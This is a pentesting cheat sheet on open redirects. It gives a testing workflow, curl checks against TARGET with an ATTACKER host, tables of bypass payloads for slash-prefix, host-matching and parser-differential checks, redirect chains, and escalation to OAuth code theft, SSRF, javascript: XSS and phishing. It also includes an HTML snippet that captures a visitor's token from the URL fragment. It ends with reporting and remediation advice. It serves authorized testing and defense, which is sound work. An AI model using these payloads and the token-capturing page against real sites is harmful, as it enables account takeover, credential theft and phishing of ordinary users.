---
title: Open redirect — Reference
brand: Open <span>redirect</span>
tagline: Open redirect reference · by what the check looks at
sub: The site sends its visitor wherever a parameter says. What the visitor carries goes along
---
A practical reference for **open redirects**: finding them, getting past the checks, and
turning them into something worth reporting. The bypasses depend on how **browsers** read an
address, so test them in a browser, not only with curl. Use only on systems you are
authorized to test.

# Workflow

```
1. Find the parameter: next= url= redirect= return= returnTo= continue= dest= goto= to= r= u=
   (logins, logouts, language switches, "leaving this site" pages, click counters, OAuth).
2. Give it another site and read the Location header: curl -si.
3. Refused? Find out what the check looks at: the start, the host, the whole text.
4. Try the forms below, and open each one in a browser: the check and the browser must disagree.
5. What travels with the redirect? A token, a code, a session, the Referer.
6. No way past the check: look for a second redirect on the same site and chain them.
```

# What it is {#what-it-is}

```bash
curl -si 'http://TARGET/login?next=http://ATTACKER/' | grep -i '^location'
```

| Kind | How to spot it |
|---|---|
| `Location` header (301, 302, 303, 307, 308) | `curl -si` |
| `<meta http-equiv="refresh" content="0;url=…">` | the page's source |
| JavaScript: `location = …`, `location.replace(…)`, `window.open(…)` | the page's scripts. `javascript:alert(1)` as the target makes it XSS |
| a hidden form field that is used after the POST (`<input name="next">`) | the form |

# It has to start with a slash {#starts-with-a-slash}

| Form | Why it works |
|---|---|
| `//ATTACKER/` | scheme-relative: the browser keeps the scheme and changes the host |
| `/\ATTACKER/` · `\/ATTACKER/` · `\\ATTACKER/` | browsers read `\` as `/` in web addresses |
| `/%09/ATTACKER/` · `/%0a/ATTACKER/` | browsers remove tabs and line breaks before reading. In a `Location` header only the tab survives the trip |
| `///ATTACKER/` · `////ATTACKER/` | against a check that looks for exactly two slashes, or a parser that sees an empty host |
| `/%2f/ATTACKER/` · `/%5cATTACKER/` | when the application decodes once more than the check |
| `https:ATTACKER` (no slashes) | the other scheme than the page's: the browser fills the slashes in |

# It looks for the site {#looks-for-the-site}

| The check | Gets through |
|---|---|
| contains `trusted.com` | `http://ATTACKER/?trusted.com` · `http://ATTACKER/trusted.com` · `http://ATTACKER/#trusted.com` |
| starts with `http://trusted.com` | `http://trusted.com@ATTACKER/` · `http://trusted.com.ATTACKER/` |
| the host ends with `trusted.com` | `http://eviltrusted.com/` (a domain you register) |
| the host starts with `trusted.` | `http://trusted.ATTACKER/` |
| a pattern with dots that are not escaped (`trusted.com`) | `http://trustedxcom.ATTACKER/` |
| a pattern checked line by line (`^…$` in Ruby, the `m` flag) | `http://ATTACKER/%0ahttp://trusted.com/` |
| a list of allowed hosts, compared after lower-casing only one side | `http://TRUSTED.com@ATTACKER/` |

# Two parsers {#parsers}

The check takes the address apart with one parser, the browser with another. Where they
disagree, the check approves one host and the browser visits a different one.

| Address | The library sees | The browser goes to |
|---|---|---|
| `http://ATTACKER\@trusted.com/` | host `trusted.com` (PHP `parse_url`) | `ATTACKER`, path `/@trusted.com/` |
| `http://ATTACKER#@trusted.com/` | host `trusted.com` (some older parsers) | `ATTACKER` |
| `http://trusted.com\.ATTACKER/` | host `trusted.com` | depends: try it |
| `http://trusted.com%2f@ATTACKER/` · `http://trusted.com%00.ATTACKER/` | varies | varies |
| `http://ATTACKER:80#@trusted.com/` · `http://trusted.com:80@ATTACKER/` | varies | `ATTACKER` |
| `http://[::ffff:7f00:1]/` · `http://2130706433/` · `http://0x7f.1/` | a host that is not on the list of refused ones | 127.0.0.1 |

```php
parse_url('http://attacker:8361\@127.0.0.1:8360/in');     // host 127.0.0.1, port 8360, user attacker, pass 8361\
```

# Chains {#chains}

When the check is right, the first hop stays on the site. Look for a second hop there:

```
/login?next=/out?to=http://ATTACKER/           a click counter, a "leaving the site" page, a short link
/login?next=/logout?return=http://ATTACKER/    another parameter with a weaker check
/login?next=/redirect/http://ATTACKER/         the target in the path
/login?next=/%2e%2e/                           a path the server itself redirects (trailing slash, case, www)
```

Whether the secret survives the second hop depends on that page: some pass the whole query
string on, and the `Referer` header carries the first address to the next site unless a
referrer policy trims it.

# What it is worth {#impact}

| With | You get |
|---|---|
| a login that appends a token, a code or a session id | the account: `…?code=`, `…?ticket=`, `…#access_token=` |
| OAuth, when `redirect_uri` only has to start with the registered address | the authorization code or the token |
| a server-side fetch with an allow list of hosts (SSRF) | a way off the list: the trusted host redirects to the internal one |
| a JavaScript redirect | XSS: `javascript:alert(document.domain)` |
| nothing else | a link on the real site that lands on your login page: phishing |

A page that sends the token of whoever opens it to your server, when the token is after `#`:

```html
<script>fetch('/log?' + encodeURIComponent(location.hash))</script>
```

# Reporting and fixing

- Show the request, the `Location` header, and what travelled with it. A redirect alone is
  often rated as informational: the secret that goes along is what makes it count.
- Do not take addresses from the request. Take a key, and look the address up in a list.
- If a path of the same site is all that is needed: require `/` followed by a letter or a
  digit, and nothing else at the start.
- For full addresses: parse once, compare scheme, host and port with a list, then build the
  address again from the parts that were checked.
- Never add a secret to an address that came from the request.
